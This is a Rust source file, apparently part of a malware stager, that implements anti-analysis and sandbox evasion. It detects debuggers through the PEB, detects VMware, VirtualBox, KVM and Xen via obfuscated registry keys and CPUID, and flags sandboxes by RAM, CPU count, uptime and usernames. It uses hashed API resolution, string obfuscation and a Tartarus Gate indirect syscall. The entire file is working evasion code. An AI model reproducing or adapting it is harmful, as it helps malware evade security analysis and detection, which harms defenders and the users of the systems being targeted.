//! Anti-analysis and sandbox evasion checks.
//!
//! All checks are best-effort — a determined reverser will bypass them.
//! They defeat automated sandboxes and casual dynamic analysis.

use std::time::{Duration, Instant};

type HKEY = isize;
const HKEY_LOCAL_MACHINE: HKEY = -2147483646isize; // 0x80000002
const KEY_READ: u32 = 0x20019;
type Win32Error = u32;

#[repr(C)]
struct MEMORYSTATUSEX {
    dw_length: u32,
    dw_memory_load: u32,
    ull_total_phys: u64,
    ull_avail_phys: u64,
    ull_total_page_file: u64,
    ull_avail_page_file: u64,
    ull_total_virtual: u64,
    ull_avail_virtual: u64,
    ull_avail_extended_virtual: u64,
}

impl Default for MEMORYSTATUSEX {
    fn default() -> Self {
        unsafe { std::mem::zeroed() }
    }
}

#[repr(C)]
struct SYSTEM_INFO {
    w_processor_architecture: u16,
    w_reserved: u16,
    dw_page_size: u32,
    lp_minimum_application_address: *mut std::ffi::c_void,
    lp_maximum_application_address: *mut std::ffi::c_void,
    dw_active_processor_mask: usize,
    dw_number_of_processors: u32,
    dw_processor_type: u32,
    dw_allocation_granularity: u32,
    w_processor_level: u16,
    w_processor_revision: u16,
}

impl Default for SYSTEM_INFO {
    fn default() -> Self {
        unsafe { std::mem::zeroed() }
    }
}

pub fn preflight_checks() -> bool {
    if is_debugged() {
        #[cfg(stager_debug)]
        println!("[DEBUG] Evasion check failed: is_debugged");
        return false;
    }
    if is_sandbox() {
        #[cfg(stager_debug)]
        println!("[DEBUG] Evasion check failed: is_sandbox");
        return false;
    }
    if is_vm() {
        #[cfg(stager_debug)]
        println!("[DEBUG] Evasion check failed: is_vm");
        return false;
    }
    if sleep_skip_detected() {
        #[cfg(stager_debug)]
        println!("[DEBUG] Evasion check failed: sleep_skip_detected");
        return false;
    }
    true
}

#[cfg(target_arch = "x86_64")]
fn is_debugged() -> bool {
    use std::arch::asm;
    let peb: u64;
    unsafe {
        asm!(
            "mov {}, gs:[0x60]",
            out(reg) peb,
            options(pure, nomem, nostack)
        );
        let being_debugged = *(peb as *const u8).add(0x02);
        let nt_global_flag = *(peb as *const u8).add(0xBC).cast::<u32>();
        being_debugged == 1 || (nt_global_flag & 0x70) != 0
    }
}

#[cfg(not(target_arch = "x86_64"))]
fn is_debugged() -> bool {
    false
}

fn is_vm() -> bool {
    let k1 = obf_macro::obf_bytes!("SOFTWARE\\VMware, Inc.\\VMware Tools\0");
    let k2 = obf_macro::obf_bytes!("SOFTWARE\\Oracle\\VirtualBox Guest Additions\0");
    let k3 = obf_macro::obf_bytes!("SOFTWARE\\Microsoft\\Virtual Machine\\Guest\\Parameters\0");
    let k4 = obf_macro::obf_bytes!("SYSTEM\\CurrentControlSet\\Services\\vmhgfs\0");
    let k5 = obf_macro::obf_bytes!("SYSTEM\\CurrentControlSet\\Services\\VBoxSF\0");

    let vm_keys: [&[u8]; 5] = [&k1, &k2, &k3, &k4, &k5];

    let check_registry = || -> Result<bool, String> {
        unsafe {
            // Resolve kernelbase.dll instead of advapi32.dll to bypass API set forwarding
            let kernelbase_wide: [u16; 15] = [
                'k' as u16, 'e' as u16, 'r' as u16, 'n' as u16, 'e' as u16, 'l' as u16,
                'b' as u16, 'a' as u16, 's' as u16, 'e' as u16, '.' as u16, 'd' as u16,
                'l' as u16, 'l' as u16, 0
            ];
            let kb_hash = crate::peb::djb2_hash_wide_case_insensitive(&kernelbase_wide);
            let kb = crate::peb::get_module_handle(kb_hash);
            if kb.is_null() { return Ok(false); }

            let reg_open_hash = crate::peb::djb2_hash(b"RegOpenKeyExA");
            let reg_open_ptr = crate::peb::get_proc_address(kb, reg_open_hash);
            let reg_close_hash = crate::peb::djb2_hash(b"RegCloseKey");
            let reg_close_ptr = crate::peb::get_proc_address(kb, reg_close_hash);

            if reg_open_ptr.is_null() || reg_close_ptr.is_null() { return Ok(false); }

            let reg_open_key: unsafe extern "system" fn(HKEY, *const u8, u32, u32, *mut HKEY) -> Win32Error = std::mem::transmute(reg_open_ptr);
            let reg_close_key: unsafe extern "system" fn(HKEY) -> Win32Error = std::mem::transmute(reg_close_ptr);

            for key_path in vm_keys {
                let mut hkey: HKEY = 0;
                let result = reg_open_key(
                    HKEY_LOCAL_MACHINE,
                    key_path.as_ptr(),
                    0,
                    KEY_READ,
                    &mut hkey,
                );
                if result == 0 {
                    let _ = reg_close_key(hkey);
                    return Ok(true);
                }
            }
            Ok(false)
        }
    };

    if let Ok(true) = check_registry() {
        return true;
    }

    #[cfg(target_arch = "x86_64")]
    {
        let cpuid1 = core::arch::x86_64::__cpuid(1);
        if cpuid1.ecx & (1 << 31) != 0 {
            let cpuid_hv = core::arch::x86_64::__cpuid(0x40000000);
            let mut vendor = [0u8; 12];
            vendor[0..4].copy_from_slice(&cpuid_hv.ebx.to_le_bytes());
            vendor[4..8].copy_from_slice(&cpuid_hv.ecx.to_le_bytes());
            vendor[8..12].copy_from_slice(&cpuid_hv.edx.to_le_bytes());
            
            if vendor == *obf_macro::obf_bytes!("VMwareVMware") 
                || vendor == *obf_macro::obf_bytes!("VBoxVBoxVBox") 
                || vendor.starts_with(&*obf_macro::obf_bytes!("KVMKVMKVM")) 
                || vendor == *obf_macro::obf_bytes!("XenVMMXenVMM") 
            {
                return true;
            }
        }
    }
    false
}

fn is_sandbox() -> bool {
    unsafe {
        let kernel32_wide: [u16; 13] = [
            'k' as u16, 'e' as u16, 'r' as u16, 'n' as u16, 'e' as u16, 'l' as u16,
            '3' as u16, '2' as u16, '.' as u16, 'd' as u16, 'l' as u16, 'l' as u16, 0
        ];
        let k32_hash = crate::peb::djb2_hash_wide_case_insensitive(&kernel32_wide);
        let k32 = crate::peb::get_module_handle(k32_hash);
        
        if !k32.is_null() {
            // Memory check
            let mem_hash = crate::peb::djb2_hash(b"GlobalMemoryStatusEx");
            let mem_ptr = crate::peb::get_proc_address(k32, mem_hash);
            if !mem_ptr.is_null() {
                let global_memory_status_ex: unsafe extern "system" fn(*mut MEMORYSTATUSEX) -> i32 = std::mem::transmute(mem_ptr);
                let mut mem_status = MEMORYSTATUSEX {
                    dw_length: std::mem::size_of::<MEMORYSTATUSEX>() as u32,
                    ..Default::default()
                };
                if global_memory_status_ex(&mut mem_status) != 0 {
                    let gb = mem_status.ull_total_phys / (1024 * 1024 * 1024);
                    if gb < 2 {
                        return true;
                    }
                }
            }

            // CPU count check
            let sys_hash = crate::peb::djb2_hash(b"GetSystemInfo");
            let sys_ptr = crate::peb::get_proc_address(k32, sys_hash);
            if !sys_ptr.is_null() {
                let get_system_info: unsafe extern "system" fn(*mut SYSTEM_INFO) = std::mem::transmute(sys_ptr);
                let mut sys_info = SYSTEM_INFO::default();
                get_system_info(&mut sys_info);
                if sys_info.dw_number_of_processors < 2 {
                    return true;
                }
            }

            // Uptime check
            let tick_hash = crate::peb::djb2_hash(b"GetTickCount64");
            let tick_ptr = crate::peb::get_proc_address(k32, tick_hash);
            if !tick_ptr.is_null() {
                let get_tick_count_64: unsafe extern "system" fn() -> u64 = std::mem::transmute(tick_ptr);
                let uptime_ms = get_tick_count_64();
                if uptime_ms < 10 * 60 * 1000 {
                    return true;
                }
            }
        }
    }

    // Zero-heap suspicious usernames check
    unsafe {
        let kernel32_wide: [u16; 13] = [
            'k' as u16, 'e' as u16, 'r' as u16, 'n' as u16, 'e' as u16, 'l' as u16,
            '3' as u16, '2' as u16, '.' as u16, 'd' as u16, 'l' as u16, 'l' as u16, 0
        ];
        let k32_hash = crate::peb::djb2_hash_wide_case_insensitive(&kernel32_wide);
        let k32 = crate::peb::get_module_handle(k32_hash);
        
        if !k32.is_null() {
            let env_hash = crate::peb::djb2_hash(b"GetEnvironmentVariableA");
            let env_ptr = crate::peb::get_proc_address(k32, env_hash);
            if !env_ptr.is_null() {
                let get_env_var: unsafe extern "system" fn(*const u8, *mut u8, u32) -> u32 = std::mem::transmute(env_ptr);
                
                let mut buffer = [0u8; 256];
                let username_key = obf_macro::obf_bytes!("USERNAME\0");
                
                let len = get_env_var(username_key.as_ptr(), buffer.as_mut_ptr(), buffer.len() as u32);
                if len > 0 && len < buffer.len() as u32 {
                    let user_bytes = &buffer[..len as usize];
                    
                    let s1 = obf_macro::obf_bytes!("sandbox");
                    let s2 = obf_macro::obf_bytes!("malware");
                    let s3 = obf_macro::obf_bytes!("virus");
                    let s4 = obf_macro::obf_bytes!("sample");
                    let s5 = obf_macro::obf_bytes!("currentuser");
                    let s6 = obf_macro::obf_bytes!("hab");
                    let s7 = obf_macro::obf_bytes!("it-admin");
                    let s8 = obf_macro::obf_bytes!("sand box");
                    let s9 = obf_macro::obf_bytes!("maltest");
                    
                    let suspicious: [&[u8]; 9] = [
                        &s1, &s2, &s3, &s4, &s5, &s6, &s7, &s8, &s9
                    ];
                    
                    for sus in suspicious.iter() {
                        if user_bytes.windows(sus.len()).any(|window| {
                            window.iter().zip(sus.iter()).all(|(a, b)| a.to_ascii_lowercase() == b.to_ascii_lowercase())
                        }) {
                            return true;
                        }
                    }
                }
            }
        }
    }
    false
}

#[cfg(target_arch = "x86_64")]
pub fn custom_sleep(millis: u64) {
    unsafe {
        let ntdll_wide: [u16; 10] = [
            'n' as u16, 't' as u16, 'd' as u16, 'l' as u16, 'l' as u16,
            '.' as u16, 'd' as u16, 'l' as u16, 'l' as u16, 0
        ];
        let ntdll_hash = crate::peb::djb2_hash_wide_case_insensitive(&ntdll_wide);
        let ntdll = crate::peb::get_module_handle(ntdll_hash);
        
        if !ntdll.is_null() {
            let delay_hash = crate::peb::djb2_hash(b"NtDelayExecution");
            let delay_ptr = crate::peb::get_proc_address(ntdll, delay_hash);
            
            if !delay_ptr.is_null() {
                // Tartarus Gate: Sort EAT to dynamically find SSN
                let base = ntdll as *const u8;
                let e_lfanew = *(base.add(0x3C) as *const u32);
                let nt_headers = base.add(e_lfanew as usize);
                let export_dir_rva = *(nt_headers.add(0x88) as *const u32);
                let export_dir = base.add(export_dir_rva as usize);
                
                let number_of_names = *(export_dir.add(0x18) as *const u32);
                let addr_of_funcs = base.add(*(export_dir.add(0x1C) as *const u32) as usize) as *const u32;
                let addr_of_names = base.add(*(export_dir.add(0x20) as *const u32) as usize) as *const u32;
                let addr_of_ords = base.add(*(export_dir.add(0x24) as *const u32) as usize) as *const u16;

                let target_rva = (delay_ptr as usize - base as usize) as u32;
                
                let mut smaller_count = 0;
                for i in 0..number_of_names {
                    let name_rva = *addr_of_names.add(i as usize);
                    let name_ptr = base.add(name_rva as usize);
                    
                    if *name_ptr == b'Z' && *name_ptr.add(1) == b'w' {
                        let ordinal = *addr_of_ords.add(i as usize);
                        let func_rva = *addr_of_funcs.add(ordinal as usize);
                        
                        if func_rva < target_rva {
                            smaller_count += 1;
                        } else if func_rva == target_rva {
                        }
                    }
                }
                let ssn = smaller_count;

                // Find `syscall; ret` (0x0F 0x05 0xC3) gadget in ntdll
                let size_of_image = *(nt_headers.add(0x50) as *const u32) as usize;
                let mut gadget_addr = std::ptr::null();
                
                let slice = std::slice::from_raw_parts(base, size_of_image);
                for i in 0..(size_of_image - 3) {
                    if slice[i] == 0x0F && slice[i+1] == 0x05 && slice[i+2] == 0xC3 {
                        gadget_addr = base.add(i);
                        break;
                    }
                }

                if !gadget_addr.is_null() {
                    let interval: i64 = -(millis as i64 * 10000);
                    // Indirect Syscall
                    std::arch::asm!(
                        "mov r10, rcx",
                        "call {}",
                        in(reg) gadget_addr,
                        in("rcx") 0usize, // Alertable = FALSE
                        in("rdx") &interval as *const i64,
                        in("eax") ssn,
                        options(nostack)
                    );
                    return;
                }
            }
        }
    }
    std::thread::sleep(Duration::from_millis(millis));
}

#[cfg(not(target_arch = "x86_64"))]
pub fn custom_sleep(millis: u64) {
    std::thread::sleep(Duration::from_millis(millis));
}

fn sleep_skip_detected() -> bool {
    let before = Instant::now();
    custom_sleep(500);
    let elapsed = before.elapsed();
    elapsed < Duration::from_millis(400)
}
